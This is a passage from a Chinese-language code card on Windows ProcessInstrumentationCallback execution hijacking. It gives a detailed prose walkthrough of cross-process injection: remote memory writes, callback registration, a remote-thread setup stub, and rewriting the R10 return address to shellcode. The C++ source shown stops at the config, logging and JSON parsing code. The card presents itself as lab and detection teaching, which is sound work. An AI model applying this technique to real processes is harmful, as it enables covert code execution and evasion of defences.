# Instrumentation Callback 执行劫持（R-C2X-154）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64（AMD64；回调寄存器约定与回调地址范围限制随版本变化，须在目标版本实测） ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 17.x x64 工具集）、`ntdll.dll`（运行时解析 `NtSetInformationProcess`/`NtQueryInformationProcess`/`NtQuerySystemTime`） ｜ 前提与权限：仅隔离靶场自建测试进程；当前进程自设无需跨进程权限，跨进程须 `OpenProcess(PROCESS_SET_INFORMATION|PROCESS_QUERY_INFORMATION|PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ|PROCESS_CREATE_THREAD)`（通常还需管理员/`SeDebugPrivilege`）与 `--lab-owned`；回调 stub 不得触发内核重入 ｜ 动作：`OpenProcess`/`GetCurrentProcess` → `VirtualAllocEx(PAGE_READWRITE)` + `WriteProcessMemory` 写回调 stub、控制块与可选载荷并 `VirtualProtectEx` 页 0→`PAGE_EXECUTE_READ` → `NtSetInformationProcess(hProc, ProcessInstrumentationCallback=0x28, &info{Version=0, Reserved=0, Callback=remoteStub}, 16)`（外部直调或在目标内起远线程调用二选一）→ 观测每次内核返回用户态的 `R10`/`RSP` 返回帧与命中计数 → `NtSetInformationProcess(hProc, 0x28, &zero, 16)` 置空并释放远程页 ｜ 占位符：`<TARGET_PID>`、`<SHELLCODE_FILE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-154 的完整可编译 C++17 单文件实现，源文件保存为 `InstrumentationCallback执行劫持.cpp`（UTF-8 无 BOM）。面向防守方与学习者，在隔离靶场中说明 Windows `ProcessInstrumentationCallback`（信息类 `0x28`）执行劫持机制的组成、运行条件、失败分支与检测观测：进程设置该信息类后，内核在**每次从内核态返回用户态**时先调用已注册的回调地址，回调进入时原用户态返回地址在 `R10`、`RSP` 指向内核压入的返回帧，回调可将该返回地址改写到下一跳，从而在不创建远程线程、不改写 `ntdll` 桩、不挂起线程的前提下改变用户态执行流。

程序提供四种互不混用的模式：

- **`--selftest`（离线自检）**：只做四层配置合并、回调 stub 与控制块字节编码断言、`syscall`/`call` 禁止重入检查，以及本地字节数组上的栈/寄存器保存-改写-恢复模拟；**不调用 `OpenProcess`、`VirtualAllocEx`、`WriteProcessMemory` 或 `NtSetInformationProcess`**。
- **`--inspect-only`（只读观测）**：只用 `PROCESS_QUERY_INFORMATION` 打开自建靶进程并调用 `NtQueryInformationProcess(hProc, 0x28, ...)` 读取当前已注册回调状态，不分配内存、不设置回调，用于对照防守侧查询视角。
- **默认自设模式**：对**当前进程**调用 `NtSetInformationProcess(GetCurrentProcess(), 0x28, ...)`，在自有进程内分配 RX 回调页与 RW 控制块，运行若干次无害 `NtQuerySystemTime` 系统调用并读取原子命中计数，然后置空回调并释放远程页。
- **跨进程模式（须显式 `--remote` 与 `--lab-owned`）**：用 `<TARGET_PID>` 打开自建靶进程，执行 `VirtualAllocEx` + `WriteProcessMemory` + `NtSetInformationProcess` 完整链；`--via-remote-thread` 切换为在目标内起远线程调用目标自身 `ntdll!NtSetInformationProcess` 的替代路径；`--redirect` 与 `<SHELLCODE_FILE>` 用于演示把特定返回地址改写到下一跳（仅接受操作者自备的无害位置无关测试桩）。

安全边界：所有示例只使用本机占位符与隔离靶场路径，不写真实域名、公网 IP、令牌、凭据或密钥。目标必须是操作者在自建测试虚拟机内启动的**非系统、非关键、非保护（PPL）测试进程**；程序内置 PID 0/4/自身 PID 拒绝、`IsProcessCritical` 与常见系统映像名拒绝、显式 `--lab-owned` 确认。回调 stub 全程只做寄存器/栈操作与一条用户态 `lock inc`，不含 `syscall`、不含对 Win32 API 的 `call`，避免递归；测试前对测试虚拟机打快照，测试后用置空回调结束靶进程或恢复快照回收。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../项目文档/数据契约.md)「代码卡」；写法与详尽注释按 [写作规范](../../../../项目文档/写作规范.md)。检测观测依据 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[直接与间接系统调用检测映射](../../../检测响应/终端检测机制深挖/直接与间接系统调用/检测映射.md) 与 [Sysmon 日志采集](../../../检测响应/Sysmon日志采集/README.md)；同目录对照见 [线程执行劫持](线程执行劫持.md)（R-C2X-148，改写既有线程 `Rip`）与 [特殊用户 APC 注入](特殊用户APC注入.md)（R-C2X-149，排队 APC 等待可告警等待）。

证据状态：**文档核对**。本卡源码、stub 字节编码与检测说明按 Windows 调用约定、D02 约定与库内检测映射静态撰写，**未在靶场编译、未运行、未采集实机 Sysmon/ETW 事件**；`R10`/`RSP` 寄存器约定、回调地址范围限制与各 Windows 版本行为差异均标明须在目标版本实测，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **信息类 `0x28` 与结构布局**。`ProcessInstrumentationCallback = 40 (0x28)` 的参数结构为 `struct { ULONG Version; ULONG Reserved; PVOID Callback; }`：Windows x64 下 `ULONG` 4 字节、`PVOID` 8 字节并按 8 字节对齐，总长 **16 字节**（`Version=0`、`Reserved=0`）。设 `Callback=remoteStub` 启用；把整个结构清零（或仅 `Callback=nullptr`）再调同一信息类即清理。成功返回 `STATUS_SUCCESS (0)`，常见失败为 `STATUS_ACCESS_DENIED (0xC0000022)`（权限或策略拒绝）、`STATUS_INVALID_PARAMETER (0xC000000D)`（结构/版本/回调地址不被接受）、`STATUS_NOT_SUPPORTED (0xC00000BB)`（该版本或配置不支持）；这些是 `NTSTATUS` 而非 Win32 `GetLastError()`，必须按原值映射退出码。
2. **设置权限与两条调用路径**。外部进程直调 `NtSetInformationProcess(hProc, ...)` 需要目标句柄具备 `PROCESS_SET_INFORMATION (0x40)`；配合同批 `VirtualAllocEx`/`WriteProcessMemory`/`ReadProcessMemory` 实际最小需要 `0x0478 = PROCESS_SET_INFORMATION|PROCESS_QUERY_INFORMATION|PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ`；本卡统一申请 `0x047A`（额外含 `PROCESS_CREATE_THREAD` 供远线程路径使用），对非自有进程通常还需管理员与 `SeDebugPrivilege`。替代路径是在目标内起远线程执行设置：`CreateRemoteThread` 的 `lpParameter` **只能传第一个参数**，而 `NtSetInformationProcess` 需要 4 个参数，因此必须先在目标写 `ProcessInstrumentationCallbackInfo`，再写一段 6 条指令的远线程 stub 把 `RCX=-1`、`RDX=0x28`、`R8=remoteInfo`、`R9=16`、`RAX=目标 ntdll!NtSetInformationProcess` 装好并 `jmp rax`；本卡用 Toolhelp32 按 PID 定位目标 `ntdll.dll` 基址并以本地导出 RVA 计算目标地址，不假设各进程 ASLR 基址相同。远线程退出码即 `NtSetInformationProcess` 的 `NTSTATUS`。
3. **进入回调时的 `R10`/`RSP` 约定**。内核在用户态 syscall 返回路径（x64 上 `KiSystemServiceExit` 一类路径）检查进程的 `InstrumentationCallback` 并转入回调：进入时 **`R10` 保存原用户态返回 RIP**（`ntdll` syscall 桩内 `syscall` 指令之后的地址），**`RSP` 指向内核压入的返回帧**，该帧槽位由回调写入返回地址后 `ret` 消费。不要在 stub 里假设 `RCX`/`RDX` 等参数寄存器有约定含义，也不要假设 `RSP` 满足常规函数调用的 16 字节对齐 ABI；该寄存器与栈帧约定依 Windows 版本与内核路径而变，**须在目标版本用调试器核对后再使用重定向模式**。
4. **stub 的寄存器保存与 `ret` 回程**。x64 Microsoft ABI 的易失整数寄存器为 `RAX`、`RCX`、`RDX`、`R8`、`R9`、`R10`、`R11` 与 `RFLAGS`；本卡 stub 用 `push rax/rcx/rdx/r8/r9/r10/r11` + `pushfq` 全部保存，恢复时按逆序 `popfq/pop r11/.../pop rax`，全程不读写 `XMM0–XMM5`（扩展 stub 若使用 SIMD 须另行保存）。恢复后执行 `mov [rsp], r10; ret`：把（可能已被改写的）`R10` 落回内核压入的返回帧槽位，`ret` 弹出它送入 `RIP` 且 `RSP` 精确回到进入时的 `RSP+8`。漏保存任一易失寄存器、漏把 `R10` 落回栈、或 `ret` 前后 `RSP` 多减/多加了 8 字节，都会导致目标进程崩溃或死循环。
5. **`R10` 改写与下一跳的返回链**。本卡控制块给出可配置的 `WatchRip`/`NextRip`/`Enabled`：`R10 == WatchRip` 且 `Enabled != 0` 时把 `R10` 换成 `NextRip`，否则原样透传。关键易错点是**改写会替换原返回 RIP**，下一跳代码拿不到被替换前的原返回地址：下一跳必须事先知道 `WatchRip`（该 syscall 返回点的固定地址）并在完成自身逻辑后显式跳回 `WatchRip`，否则原调用者永远不会返回；若目标进程在其它 syscall 返回点也触发回调，透传分支保证不破坏原流程。默认模式 `WatchRip=0, Enabled=0`，stub 只计数、不改写，适合防守观察。
6. **禁止内核重入**。回调在每次内核→用户返回时触发，stub 内**不得调用任何会再次陷入内核并返回的 API**（`Nt*`/`LoadLibrary`/`HeapAlloc` 等），否则新一次返回又进入回调形成无限递归或栈耗尽。本卡 stub 只有整数传送、比较、条件跳转与一条用户态 `lock inc qword ptr [rax]`（总线锁定的普通内存读改写，不产生系统调用）；`--selftest` 会逐字节核对 opcode 位置，确认没有 `0F 05`（`syscall`）与 `E8`（`call rel32`）。高频进程上每次 syscall 都做一次原子自增会带来缓存行争用，只适合短时靶场观测。
7. **私有内存布局与版本限制**。远程页按系统页大小分配连续私有页：页 0 放回调 stub 并降权为 `PAGE_EXECUTE_READ`，页 1 放 `ControlBlock` 保持 `PAGE_READWRITE`，可选页 2 放 `<SHELLCODE_FILE>` 测试桩并降权为 `PAGE_EXECUTE_READ`，可选页 3 放远线程设置 stub 并降权为 `PAGE_EXECUTE_READ`；全程无 `PAGE_EXECUTE_READWRITE` 窗口，不产生 Sysmon 7（ImageLoad）模块加载。**较新 Windows 版本（含启用 CFG/CET、动态代码策略或增强回调校验的构建）可能要求回调地址落在已加载模块或满足特定范围**，私页回调会被拒为 `STATUS_INVALID_PARAMETER`/`STATUS_ACCESS_DENIED`，须在目标版本实测；本卡不绕过这些策略。
8. **只读模式与证据边界**。`--selftest` 不触碰进程；`--inspect-only` 只读查询 `ProcessInstrumentationCallback` 信息类，不分配、不设置。两者都用 D02 的 `stderr` JSON Lines 与 0–4 退出码输出，日志只记阶段、PID、NTSTATUS、字节数与命中增量，不记绝对地址、载荷字节或凭据。

## 配置、占位符与日志

占位符只列本卡用到的 D02 第 2 节项：`<TARGET_PID>`、`<SHELLCODE_FILE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>`；不扩展新占位符。

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32，D02 默认 `1234`（仅示意）；十进制正整数，避开 PID 0/4 与当前进程 PID | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT`（数字宏，不加引号） | `--pid` | `--remote`/`--inspect-only` 的自建靶进程 PID；跨进程/只读模式须由命令行/环境/JSON 显式提供，且经 `IsProcessCritical` 与系统映像名校验 |
| `<SHELLCODE_FILE>` | path，D02 默认 `./payload/shellcode.bin`；1 B–16 MiB，路径 ≤260 字符，不提交二进制 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | 自备无害位置无关测试桩原始字节；仅 `--redirect` 模式读取并写入目标 RX 载荷页，须自行保护易失寄存器、不含 `syscall` 并跳回 `WatchRip` |
| `<CONFIG_FILE>` | path，D02 默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT` | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键；显式指定但不存在退出 1（`E_ARG`） |
| `<LOG_LEVEL>` | enum，D02 默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不写 |

本卡自有命令行选项（不是 D02 占位符）：`--selftest`（离线 stub 编码与栈模拟自检）、`--inspect-only`（只读查询目标回调信息类）、`--lab-owned`（跨进程/重定向模式的显式靶场确认开关）、`--remote`（跨进程模式，需 `<TARGET_PID>`）、`--via-remote-thread`（经目标内远线程设置回调）、`--redirect`（启用 `R10` 改写，需 `--watch-rip <0xHEX>` 与 `--next-rip <0xHEX>` 或 `<SHELLCODE_FILE>`）、`--watch-rip <0xHEX>`、`--next-rip <0xHEX>`、`--help`。四层合并顺序为 `命令行 > CSKF_* 环境变量（非空才生效）> JSON 字段 > 编译期默认宏`。错误分类按 D02 第 3.2 节与第 5.1 节：未知/缺值参数、数值越界、非枚举日志级别、非自检模式未显式提供 `<TARGET_PID>`、缺少 `--lab-owned`、显式配置不存在退出 1（`E_ARG`）；JSON 语法/BOM/非 UTF-8/重复键/顶层非对象/空文件/超 1 MiB 退出 3（`E_JSON`）；JSON 字段类型不符或环境变量数字解析失败退出 3（`E_VERIFY`）；配置读取或进程访问被拒退出 4（`E_PERM`）；`STATUS_ACCESS_DENIED` 映射 4（`E_PERM`），`STATUS_INVALID_PARAMETER`/`STATUS_NOT_SUPPORTED` 映射 3（`E_VERIFY`），其余 `NTSTATUS` 映射 2（`E_INTERNAL`）。

隔离靶场 `cskf.json` 示例（仅本卡用到的 4 个字段，合法 JSON，可用 `jq -e . cskf.json >/dev/null` 校验；不含真实令牌、凭据与主机信息）：

```json
{
  "target_pid": 1234,
  "shellcode_file": "./payload/shellcode.bin",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用；运行前把 `1234` 换成操作者自建靶进程 PID（`Get-Process -Id <TARGET_PID>` 确认），`shellcode_file` 指向自备无害测试桩；测试后删除，不提交入库。
检测/噪声：读取配置只在操作端产生普通文件读；`config.loaded` 只记 PID、日志级别、模式标记与是否加载 JSON，不打印配置原文、路径以外的地址或载荷内容。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `icallback`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）；可选 `err`、`bytes`、`duration_ms`。事件名：`config.load`、`config.default_missing`、`config.unknown_field`、`config.loaded`、`selftest.begin`、`selftest.ok`、`inspect.ok`、`target.checked`、`region.allocated`、`stub.written`、`callback.set`、`callback.query`、`observe.hits`、`callback.clear`、`run.ok`、`rollback.forced`、`fatal`。

一条虚构的成功流程日志示例（时间戳、PID 与计数均为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.100Z","level":"INFO","component":"icallback","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: pid=1234 mode=self log_level=INFO json_loaded=1"}
{"ts":"2026-12-23T08:00:00.104Z","level":"INFO","component":"icallback","event":"region.allocated","session_id":"","task_id":"","rc":0,"msg":"private pages allocated: pages=2","bytes":8192}
{"ts":"2026-12-23T08:00:00.106Z","level":"INFO","component":"icallback","event":"stub.written","session_id":"","task_id":"","rc":0,"msg":"callback stub written and protected RX","bytes":59}
{"ts":"2026-12-23T08:00:00.108Z","level":"INFO","component":"icallback","event":"callback.set","session_id":"","task_id":"","rc":0,"msg":"ProcessInstrumentationCallback installed: class=0x28 version=0 via=direct"}
{"ts":"2026-12-23T08:00:00.112Z","level":"INFO","component":"icallback","event":"observe.hits","session_id":"","task_id":"","rc":0,"msg":"callback hit delta observed: delta=71 syscalls=64","bytes":64}
{"ts":"2026-12-23T08:00:00.115Z","level":"INFO","component":"icallback","event":"callback.clear","session_id":"","task_id":"","rc":0,"msg":"ProcessInstrumentationCallback cleared: status=0x00000000"}
{"ts":"2026-12-23T08:00:00.116Z","level":"INFO","component":"icallback","event":"run.ok","session_id":"","task_id":"","rc":0,"msg":"callback demo finished; private pages released"}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的临时文件，用完删除，不提交入库；可用 `jq -c . verify.jsonl` 逐行校验；`observe.hits` 的 `bytes` 字段记本次主动触发的系统调用次数，命中增量写在 `msg` 中，具体值随后台线程活动变化。
检测/噪声：日志为本程序自产审计记录，不是 Windows/Sysmon/EDR 系统遥测；`msg` 不含绝对地址、载荷字节、令牌或凭据。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 全部 stub 编码与栈模拟断言通过；`--inspect-only` 成功读取信息类；自设或跨进程设置 → 观测 → 置空回调 → 释放远程页全部完成 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数、缺值/空值、十进制或十六进制数值格式非法、`<TARGET_PID>` 为 0/4/自身 PID 或命中系统映像/关键进程黑名单、跨进程或只读模式未显式提供 PID、跨进程或重定向缺少 `--lab-owned`、`--remote` 与 `--inspect-only` 互斥、显式 `--config` 不存在、`<SHELLCODE_FILE>` 找不到（`E_NOT_FOUND`）或大小/路径越界、`--redirect` 缺 `--watch-rip` |
| 2 | `E_INTERNAL` | `OpenProcess` 非权限类失败、`VirtualAllocEx`/`WriteProcessMemory`/`VirtualProtectEx`/`ReadProcessMemory` 非权限失败或短写、`CreateRemoteThread`/等待线程失败、`NtSetInformationProcess` 返回其它 `NTSTATUS`、未预期 C++ 异常 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容（`E_JSON`）；JSON/环境字段类型不符、非 x64 或页大小非 4096、`-` 负数或数值越界、`NtQueryInformationProcess`/`NtSetInformationProcess` 返回 `STATUS_INVALID_PARAMETER` 或 `STATUS_NOT_SUPPORTED`、回读校验不一致、远线程设置 stub 中目标 `ntdll` RVA 越界（`E_VERIFY`） |
| 4 | `E_PERM` | 配置文件读取被拒、`OpenProcess` 返回 `ERROR_ACCESS_DENIED`、`NtSetInformationProcess` 返回 `STATUS_ACCESS_DENIED`（跨进程通常需管理员/`SeDebugPrivilege`，私页回调地址在较新版本可能触发此错误） |

构建：`cl /nologo /EHa /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS InstrumentationCallback执行劫持.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 本机工具命令提示符；Windows SDK 10.0.22621；`/EHa` 使部分 SEH 异常也可进入 `catch(...)` 触发守卫清理；输出 `InstrumentationCallback执行劫持.exe`，`.exe`/`.obj` 不提交）。

校验：`InstrumentationCallback执行劫持.exe --selftest`（离线核对四层配置合并、回调 stub 长度/opcode/`syscall` 与 `call` 禁止、远线程 stub 编码与 `lock inc` 位置、栈/寄存器透传与重定向模拟；期望 `stdout` 输出 `selftest ok: stub_bytes=... control_bytes=32 no_syscall=1 no_call=1 stack_roundtrip=1 redirect_ok=1 json_parse=1 no_target_touch=1`、退出码 0，`stderr` 为 D02 JSON Lines，可重定向后 `jq -c . verify.jsonl` 校验；示例 JSON 另用 `jq -e . cskf.json >/dev/null` 校验）。

## 代码单元

源码按职责分为 12 段，下方每段依次给出 1–3 句解析、一个代码块与紧邻的 `条件：`、`检测/噪声：` 两行。各段按源码顺序排列，段边界落在函数或完整类型定义边界；按序拼合（去掉各块首行段标注注释）即得 `InstrumentationCallback执行劫持.cpp`，可由上方 `构建：` 命令直接编译。注释按 [写作规范](../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，说明意图、约束与失败走向；字节编码与版本差异在注释中逐处标明。

### 1. 编译前提、编译期默认宏、常量与数据结构

本段给出 Windows 头文件包含顺序、D02 编译期默认宏、信息类 `0x28` 与 16 字节结构定义、控制权块布局、`Options`/`CardError` 与全局日志阈值。所有结构与常量只存在于本程序映像中，不在目标进程创建任何辅助模块。

```cpp
// InstrumentationCallback执行劫持.cpp 第 1/12 段：编译前提、宏默认值、常量与数据结构
// Instrumentation Callback 执行劫持（R-C2X-154）防守教学实现。
// 边界：仅隔离靶场自建进程；默认当前进程自设，跨进程需 --remote 与 --lab-owned。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10 基线：声明 IsProcessCritical 等接口
#endif
#include <windows.h>
#include <tlhelp32.h>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include <exception>
#include <string>
#include <vector>

namespace {

// D02 编译期默认宏：仅作兜底示意值，真实值由命令行 > 环境变量 > JSON 覆盖。
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 1234
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif

// ProcessInstrumentationCallback=40(0x28)；x64 下信息结构为 ULONG+ULONG+PVOID=16 字节。
constexpr ULONG kProcessInstrumentationCallback = 0x28;
constexpr ULONG kCallbackInfoSize = 16;
// 跨进程权限掩码 0x047A：SET_INFORMATION|QUERY_INFORMATION|VM_OPERATION|VM_WRITE|VM_READ|CREATE_THREAD；
// 前五项对应外部直调，CREATE_THREAD 供 --via-remote-thread 路径使用。
constexpr DWORD kAccessMask = PROCESS_SET_INFORMATION | PROCESS_QUERY_INFORMATION |
                              PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |
                              PROCESS_CREATE_THREAD;
constexpr DWORD kMaxCfgBytes = 1048576;       // D02 配置上限 1 MiB
constexpr DWORD kMaxPathChars = 260;          // D02 路径长度上限
constexpr DWORD kMaxStubBytes = 4096;         // 回调 stub 与远线程 stub 单页容量上限
constexpr DWORD kMaxPayloadBytes = 16777216;  // D02 <SHELLCODE_FILE> 上限 16 MiB
constexpr int kLogDebug = 0, kLogInfo = 1, kLogWarn = 2, kLogError = 3;

// NTSTATUS 常量来自 ntdll，不使用 Win32 ERROR_*；0 表示 STATUS_SUCCESS。
constexpr NTSTATUS kNtSuccess = 0L;
constexpr NTSTATUS kNtAccessDenied = static_cast<NTSTATUS>(0xC0000022L);
constexpr NTSTATUS kNtInvalidParameter = static_cast<NTSTATUS>(0xC000000DL);
constexpr NTSTATUS kNtNotSupported = static_cast<NTSTATUS>(0xC00000BBL);
constexpr NTSTATUS kNtInvalidHandle = static_cast<NTSTATUS>(0xC0000008L);

// ntdll 导出函数指针类型，运行时按 System32 模块解析，不链 ntdll.lib。
using PFN_NT_SET_INFO = NTSTATUS (NTAPI*)(HANDLE, ULONG, PVOID, PULONG);
using PFN_NT_QUERY_INFO = NTSTATUS (NTAPI*)(HANDLE, ULONG, PVOID, PULONG, PULONG);
using PFN_NT_QUERY_TIME = NTSTATUS (NTAPI*)(PLARGE_INTEGER);

// 信息类 0x28 的参数结构：Version 固定 0、Reserved 固定 0、Callback 为进程内回调地址或 NULL。
struct ProcessInstrumentationCallbackInfo {
    ULONG Version;
    ULONG Reserved;
    PVOID Callback;
};
static_assert(sizeof(ProcessInstrumentationCallbackInfo) == 16, "x64 info layout must be 16 bytes");

// ControlBlock 位于 RW 私有页前 32 字节，由回调 stub 以用户态原子指令读写。
// +0x00 Hits 每次内核→用户返回自增；+0x08 WatchRip 与 +0x10 NextRip 控制重定向；+0x18 Enabled 开关。
struct ControlBlock {
    UINT64 Hits;
    UINT64 WatchRip;
    UINT64 NextRip;
    BYTE Enabled;
    BYTE Reserved[7];
};
static_assert(sizeof(ControlBlock) == 32, "control block layout");

// Options 保存四层合并前的命令行值、模式开关与仅本次运行有效的重定向地址。
struct Options {
    std::string configPath; bool cliConfig = false;
    unsigned long pid = 0; bool cliPid = false;
    std::string shellcodeFile; bool cliShellcode = false, hasShellcode = false;
    std::string logLevel; bool cliLogLevel = false;
    unsigned long long watchRip = 0, nextRip = 0;
    bool help = false, selftest = false, inspectOnly = false, labOwned = false;
    bool remoteMode = false, viaRemoteThread = false, redirect = false;
};

// CardError 把 D02 退出码与 E_* 短码携带到 main 统一输出 fatal 日志。
struct CardError : std::exception {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* s, const std::string& d)
        : code(c), shortCode(s), detail(d) {}
    const char* what() const noexcept override { return detail.c_str(); }
};

int g_logThreshold = kLogInfo;  // 由 loadConfig 按四层合并结果设置
```
条件：见卡头前提；本段只含声明与常量，需 MSVC x64 与 Windows SDK 10.0.22621，`static_assert` 保证 x64 结构布局；非 x64 构建在编译期即失败。
检测/噪声：无独立运行行为；常量与结构体只位于本程序 `MEM_IMAGE` 映像，不产生任何进程或内存遥测。

### 2. JSON Lines 日志与 UTF-8 校验

本段实现 D02 第 4 节的 `emitLog`（固定字段 + 可选字段、单行 ≤256 字符、按级别过滤）与 `validUtf8`；日志按 `<LOG_LEVEL>` 过滤，低于阈值或写失败都不改变程序退出码。

```cpp
// InstrumentationCallback执行劫持.cpp 第 2/12 段：JSON Lines 日志与 UTF-8 校验
int levelOf(const char* s) {
    // 仅接受 D02 第 2.4 节四个枚举值，其他一律返回 -1 由调用方按 E_ARG 拒绝。
    if (!std::strcmp(s, "DEBUG")) return kLogDebug;
    if (!std::strcmp(s, "INFO")) return kLogInfo;
    if (!std::strcmp(s, "WARN")) return kLogWarn;
    if (!std::strcmp(s, "ERROR")) return kLogError;
    return -1;
}
// jsonEscape：把单行文本转义为 JSON 字符串内容，不额外转义非 ASCII 字符。
std::string jsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        // 控制字符必须转义，避免破坏每行一个 JSON 对象的 JSON Lines 约束。
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c == '\n') out += "\\n";
        else if (c == '\r') out += "\\r";
        else if (c == '\t') out += "\\t";
        else if (c < 0x20) {
            char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b;
        } else out += static_cast<char>(c);
    }
    return out;
}
// emitLog：按 D02 第 4 节向 stderr 写一条 JSON Lines；低于阈值或写失败不改退出码。
void emitLog(int level, const char* event, int rc, const std::string& msg,
             const char* err = nullptr, long long bytes = -1, long long duration_ms = -1) {
    if (level < g_logThreshold) return;  // 按 <LOG_LEVEL> 过滤
    SYSTEMTIME st; GetSystemTime(&st);   // UTC 系统时间，毫秒精度
    char ts[40];
    std::snprintf(ts, sizeof(ts), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
                  st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond,
                  st.wMilliseconds);
    std::string trimmed = msg;
    if (trimmed.size() > 256) trimmed.resize(256);  // msg 上限 256 字符
    std::string line = std::string("{\"ts\":\"") + ts + "\",\"level\":\"" +
        (level == kLogDebug ? "DEBUG" : level == kLogInfo ? "INFO" :
         level == kLogWarn ? "WARN" : "ERROR") +
        "\",\"component\":\"icallback\",\"event\":\"" + jsonEscape(event) +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(trimmed) + "\"";
    // 可选字段按需追加，不写 null 占位；err 同样限长 256 字符。
    if (err) {
        std::string e(err); if (e.size() > 256) e.resize(256);
        line += ",\"err\":\"" + jsonEscape(e) + "\"";
    }
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (duration_ms >= 0) line += ",\"duration_ms\":" + std::to_string(duration_ms);
    try { std::fprintf(stderr, "%s}\n", line.c_str()); std::fflush(stderr); }
    catch (...) { /* 重定向失败不影响主流程退出码 */ }
}
// validUtf8：按 RFC 3629 拒绝非法序列与代理项，配置层与 MiniJson 共用。
bool validUtf8(const std::string& s) {
    for (size_t i = 0; i < s.size();) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 :
                   (c & 0xF8) == 0xF0 ? 4 : 0;
        if (n == 0 || i + n > s.size()) return false;
        unsigned int cp = c & (0x7F >> n);
        for (size_t k = 1; k < n; ++k) {
            unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (d & 0x3F);
        }
        // 拒绝过短编码、UTF-16 代理项与超出 U+10FFFF 的码点。
        if (cp < (n == 2 ? 0x80u : n == 3 ? 0x800u : 0x10000u) || cp > 0x10FFFFu ||
            (cp >= 0xD800u && cp <= 0xDFFFu)) return false;
        i += n;
    }
    return true;
}
```
条件：见卡头前提；本段另需可写 `stderr`，不产生目标侧改动；时间戳取自 `GetSystemTime` 的 UTC 毫秒值。
检测/噪声：日志为本程序自产 JSON Lines，非系统遥测；`emitLog` 不写配置原文、绝对地址与载荷字节；写失败不改变退出码。

### 3. 严格最小 JSON 解析器

本段实现只读取本卡 3 个字段的 `MiniJson`：拒绝 UTF-8 BOM、非法 UTF-8、重复键、尾随内容与 `NaN/Infinity`，未知字段做完整语法跳过且不打印字段名与值。

```cpp
// InstrumentationCallback执行劫持.cpp 第 3/12 段：严格最小 JSON 解析器
// MiniJson：只读本卡 3 个字段的严格子集解析器；解析期间持有 text 引用。
class MiniJson {
public:
    explicit MiniJson(const std::string& text) : s_(text) {}
    bool hasPid = false, hasShellcode = false, hasLevel = false;
    bool badType = false, dupKey = false;
    unsigned long pid = 0;
    std::string shellcode, level;
    // parse：要求顶层对象、无重复键、无尾随内容；失败时由 caller 区分 E_JSON/E_VERIFY。
    bool parse() {
